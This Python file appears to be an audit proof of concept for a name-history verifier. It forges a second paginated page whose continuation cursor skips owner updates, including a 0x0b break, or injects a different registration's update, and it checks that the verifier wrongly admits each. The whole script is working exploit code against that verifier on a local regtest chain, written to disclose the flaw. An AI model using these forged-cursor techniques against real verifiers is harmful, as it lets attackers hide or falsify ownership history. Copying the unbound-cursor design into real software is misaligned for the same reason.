#!/usr/bin/env python3
"""PoC (HIGH): Tier-2 paginated cursor handoff is unbound -> mid-history name updates (incl. a 0x0b break) are skipped.

Claim under test (profiles/PROFILE-artifact-v1.md §3, "Unbroken name-UTXO chain ... cursor continuity"):
    "For every i >= 1: updates[i] MUST spend exact (updates[i-1].txid, updates[i-1].name_vout)
     (proving zero skipped updates, zero injected cross-registration updates, and zero hidden 0x0b breaks)"

Reality: `Tier1Verifier.verify_tier2_name_history_page` (tools/seallink_verifier.py:7971-8252) takes the continuation
cursor `(cursor_txid, cursor_vout, cursor_height)` from the PRESENTER's page (lines 8102-8107) and has no parameter to
bind it to the previous page's verified `next_cursor`; `details` does not even return the verified cursor
(lines 8245-8251). The reference multi-page flow (conformance/traces-regtest/run_traces_regtest.py:3852-3858) hands
over only `next_header_checkpoint`. So a presenter serves page 1 = [FIRSTUPDATE, U1] and a "page 2" whose cursor
jumps to U3: every page ADMITs, and U2 (owner-authored SLNK 0x0b break) + U3 never reach the verifier.

Every transaction is a real BIP-143-signed nVersion=0x7100 name tx in a PoW-valid regtest header chain built by
spv_kit; the code under audit is imported unmodified. Exit code 0 == vulnerability reproduced.
"""
from __future__ import annotations

import inspect
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

from spv_kit import (  # noqa: E402
    banner, extend, firstupdate_tx, key, name_new_tx, p2wpkh_spk, page, regtest_chain_start, sl, sv,
    tier2_verifier, update_tx, verdict,
)

NAME = "id/poc-cursor"
sk, pk = key("spec4-cursor-owner")
spk = p2wpkh_spk(pk)
POL = {"kind": "key", "pk": pk}
rand = b"\x07" * 20

nn = name_new_tx(spk, NAME, rand)
fu = firstupdate_tx(nn, sk, pk, spk, NAME, rand, b"")
u1 = update_tx(fu, 0, sk, pk, spk, NAME, b"")
# U2: owner-authored SIGHASH_ALL update carrying an SLNK 0x0b frame (the "break" the profile says cannot be hidden).
u2 = update_tx(u1, 0, sk, pk, spk, NAME, b"", extra_outputs=[(0, sl.encode_opreturn(0x0B, "cd" * 32, h_c=100))])
u3 = update_tx(u2, 0, sk, pk, spk, NAME, b"")
u4 = update_tx(u3, 0, sk, pk, spk, NAME, b"")

chain = regtest_chain_start(100)
extend(chain, 10, txs_at={101: [fu], 103: [u1], 105: [u2], 107: [u3], 109: [u4]})
B = {b.height: b for b in chain}
txid = lambda raw: sl.parse_raw_tx(raw)["txid"]  # noqa: E731
REG = {"txid": txid(fu), "vout": 0}
P = {"fu": B[101].proof(0, nn), "u1": B[103].proof(0, fu), "u2": B[105].proof(0, u1),
     "u3": B[107].proof(0, u2), "u4": B[109].proof(0, u3)}
hdrs = lambda lo, hi: [B[h].header_entry() for h in range(lo, hi + 1)]  # noqa: E731


def summary(res: sv.VerifierResult) -> list[tuple[int, str, str | None]]:
    return [(u["block_height"], u["op"], u.get("slnk_frame", {}).get("action")) for u in res.details.get("verified_updates", [])]


def has_break(*results: sv.VerifierResult) -> bool:
    return any(a == "0x0b" for r in results for (_, _, a) in summary(r))


v = tier2_verifier()
ok = True

banner("Control A — honest single page [FU, U1, U2(0x0b), U3, U4]")
rA = v.verify_tier2_name_history_page(page(NAME, REG, hdrs(100, 110), [P["fu"], P["u1"], P["u2"], P["u3"], P["u4"]]), POL)
print(" ", verdict(rA), summary(rA))
ok &= rA.verdict == "ADMIT" and has_break(rA)

banner("Control B — single page that skips U2/U3 is refused (in-page continuity works)")
rB = v.verify_tier2_name_history_page(page(NAME, REG, hdrs(100, 110), [P["fu"], P["u1"], P["u4"]]), POL)
print(" ", verdict(rB))
ok &= (rB.verdict, rB.refusal_code) == ("REFUSE", "TICKET_PROOF_INVALID")

banner("Page 1 (shared by the honest and the attacking presenter) — [FU, U1], next_cursor = U1")
page1 = page(NAME, REG, hdrs(100, 104), [P["fu"], P["u1"]], has_more=True,
             next_cursor={"height": 103, "owner_policy": POL, "txid": txid(u1), "vout": 0})
r1 = v.verify_tier2_name_history_page(page1, POL)
print(" ", verdict(r1), summary(r1))
ok &= r1.verdict == "ADMIT"
ckpt = r1.details["next_header_checkpoint"]  # the ONLY cross-page state the reference flow carries forward
pol_next = r1.details["final_owner_policy"]

banner("Control C — honest page 2: cursor = U1 (page 1's next_cursor), updates [U2(0x0b), U3, U4]")
page2_honest = page(NAME, REG, hdrs(104, 110), [P["u2"], P["u3"], P["u4"]],
                    cursor_txid=txid(u1), cursor_vout=0, cursor_height=103, cursor_owner_policy=POL)
rC = v.verify_tier2_name_history_page(page2_honest, pol_next, trusted_checkpoint=ckpt)
print(" ", verdict(rC), summary(rC))
ok &= rC.verdict == "ADMIT" and has_break(rC)

banner("ATTACK — forged page 2: cursor jumps to U3 (NOT page 1's next_cursor), updates [U4]")
page2_forged = page(NAME, REG, hdrs(104, 110), [P["u4"]],
                    cursor_txid=txid(u3), cursor_vout=0, cursor_height=107, cursor_owner_policy=POL)
rX = v.verify_tier2_name_history_page(page2_forged, pol_next, trusted_checkpoint=ckpt)
print(" ", verdict(rX), summary(rX))
print("  page1.next_cursor      =", (page1["next_cursor"]["txid"][:16] + "..", page1["next_cursor"]["height"]))
print("  forged page2 cursor    =", (page2_forged["cursor_txid"][:16] + "..", page2_forged["cursor_height"]))
combined = summary(r1) + summary(rX)
print("  history the verifier ADMITted across both pages:", combined)
print("  verified_tip_height =", rX.details.get("verified_tip_height"), "| 0x0b break seen:", has_break(r1, rX))
attack_ok = rX.verdict == "ADMIT" and not has_break(r1, rX) and [h for h, _, _ in combined] == [101, 103, 109]
ok &= attack_ok

banner("ATTACK variant — header-only continuation page with a cursor that does not exist on chain at all")
page2_void = page(NAME, REG, hdrs(104, 110), [], cursor_txid="ee" * 32, cursor_vout=7, cursor_height=110)
rV = v.verify_tier2_name_history_page(page2_void, pol_next, trusted_checkpoint=ckpt)
print(" ", verdict(rV), "verified_updates =", summary(rV), "final_owner_policy == expected:", rV.details.get("final_owner_policy") == POL)
ok &= rV.verdict == "ADMIT"

banner("ATTACK 2 — cross-registration injection: a later registration's update is ADMITted as history of the pinned one")
# Lineage R1 (pinned NamePin.registration) is registered by the victim P and expires (regtest D = 30). The attacker
# re-registers the same spelling (lineage R2), writes a poisoned value, and transfers the R2 output to P's script
# ("receiving a name output proves neither authorship nor consent", SPEC-02 §3.3). P's wallet later renews the output
# it holds with the value it found. That renewal is a P-signed SIGHASH_ALL self-update — of R2, not of R1.
import json  # noqa: E402

XNAME = "id/poc-xreg"
sk_a, pk_a = key("spec4-cursor-attacker")
spk_a = p2wpkh_spk(pk_a)
atk_role = sl.xonly_pubkey(sl.deterministic_privkey("spec4-cursor-attacker-role"))
poison = json.dumps({"link": {"grant": atk_role}}, separators=(",", ":"), sort_keys=True).encode()
nn1 = name_new_tx(spk, XNAME, b"\x01" * 20, funding_tag=b"\x31")
fu1 = firstupdate_tx(nn1, sk, pk, spk, XNAME, b"\x01" * 20, b"{}")
nn2 = name_new_tx(spk_a, XNAME, b"\x02" * 20, funding_tag=b"\x32")
fu2 = firstupdate_tx(nn2, sk_a, pk_a, spk_a, XNAME, b"\x02" * 20, b"{}")
gift = update_tx(fu2, 0, sk_a, pk_a, spk, XNAME, poison)   # attacker -> victim's script, attacker-chosen value
renew = update_tx(gift, 0, sk, pk, spk, XNAME, poison)     # victim renews what its wallet holds
xchain = regtest_chain_start(100)
extend(xchain, 48, txs_at={101: [fu1], 140: [fu2], 142: [gift], 144: [renew]})
XB = {b.height: b for b in xchain}
xh = lambda lo, hi: [XB[h].header_entry() for h in range(lo, hi + 1)]  # noqa: E731
REG1 = {"txid": txid(fu1), "vout": 0}
xp1 = page(XNAME, REG1, xh(100, 104), [XB[101].proof(0, nn1)], has_more=True,
           next_cursor={"height": 101, "owner_policy": POL, "txid": txid(fu1), "vout": 0})
rx1 = v.verify_tier2_name_history_page(xp1, POL)
xp2 = page(XNAME, REG1, xh(104, 148), [XB[144].proof(0, gift)],
           cursor_txid=txid(gift), cursor_vout=0, cursor_height=142, cursor_owner_policy=POL)
rx2 = v.verify_tier2_name_history_page(xp2, rx1.details["final_owner_policy"], trusted_checkpoint=rx1.details["next_header_checkpoint"])
rx_ctl = v.verify_tier2_name_history_page(page(XNAME, REG1, xh(100, 148), [XB[101].proof(0, nn1), XB[144].proof(0, gift)]), POL)
print("  page 1 (registration R1, [FIRSTUPDATE]):", verdict(rx1))
print("  forged page 2 (registration field still R1, cursor = R2's gifted output):", verdict(rx2))
for u in rx2.details.get("verified_updates", []):
    print(f"    height {u['block_height']} {u['op']} owner_authored={u['owner_authored']} value={u['value']}")
print("  control — the same two updates in ONE page:", verdict(rx_ctl))
inj = rx2.details.get("verified_updates", [{}])[-1] if rx2.verdict == "ADMIT" else {}
ok &= (rx1.verdict == "ADMIT" and rx2.verdict == "ADMIT" and inj.get("owner_authored") is True
       and atk_role in inj.get("value", "") and rx_ctl.refusal_code == "TICKET_PROOF_INVALID")

banner("API surface — nothing lets a caller bind the continuation cursor, and details omit the verified cursor")
params = list(inspect.signature(sv.Tier1Verifier.verify_tier2_name_history_page).parameters)
print("  parameters:", params)
print("  details keys:", sorted(rX.details))
no_cursor_api = not any("cursor" in p for p in params) and not any("cursor" in k for k in rX.details)
ok &= no_cursor_api

print()
if ok:
    print("[CONFIRMED] forged continuation cursor ADMITs: (1) U2 (SLNK 0x0b) and U3 are skipped across the page handoff; "
          "(2) an update of a DIFFERENT registration is reported as owner-authored history of the pinned one; "
          "(3) the verifier API offers no cursor binding")
    sys.exit(0)
print("[NOT-REPRODUCED]")
sys.exit(1)
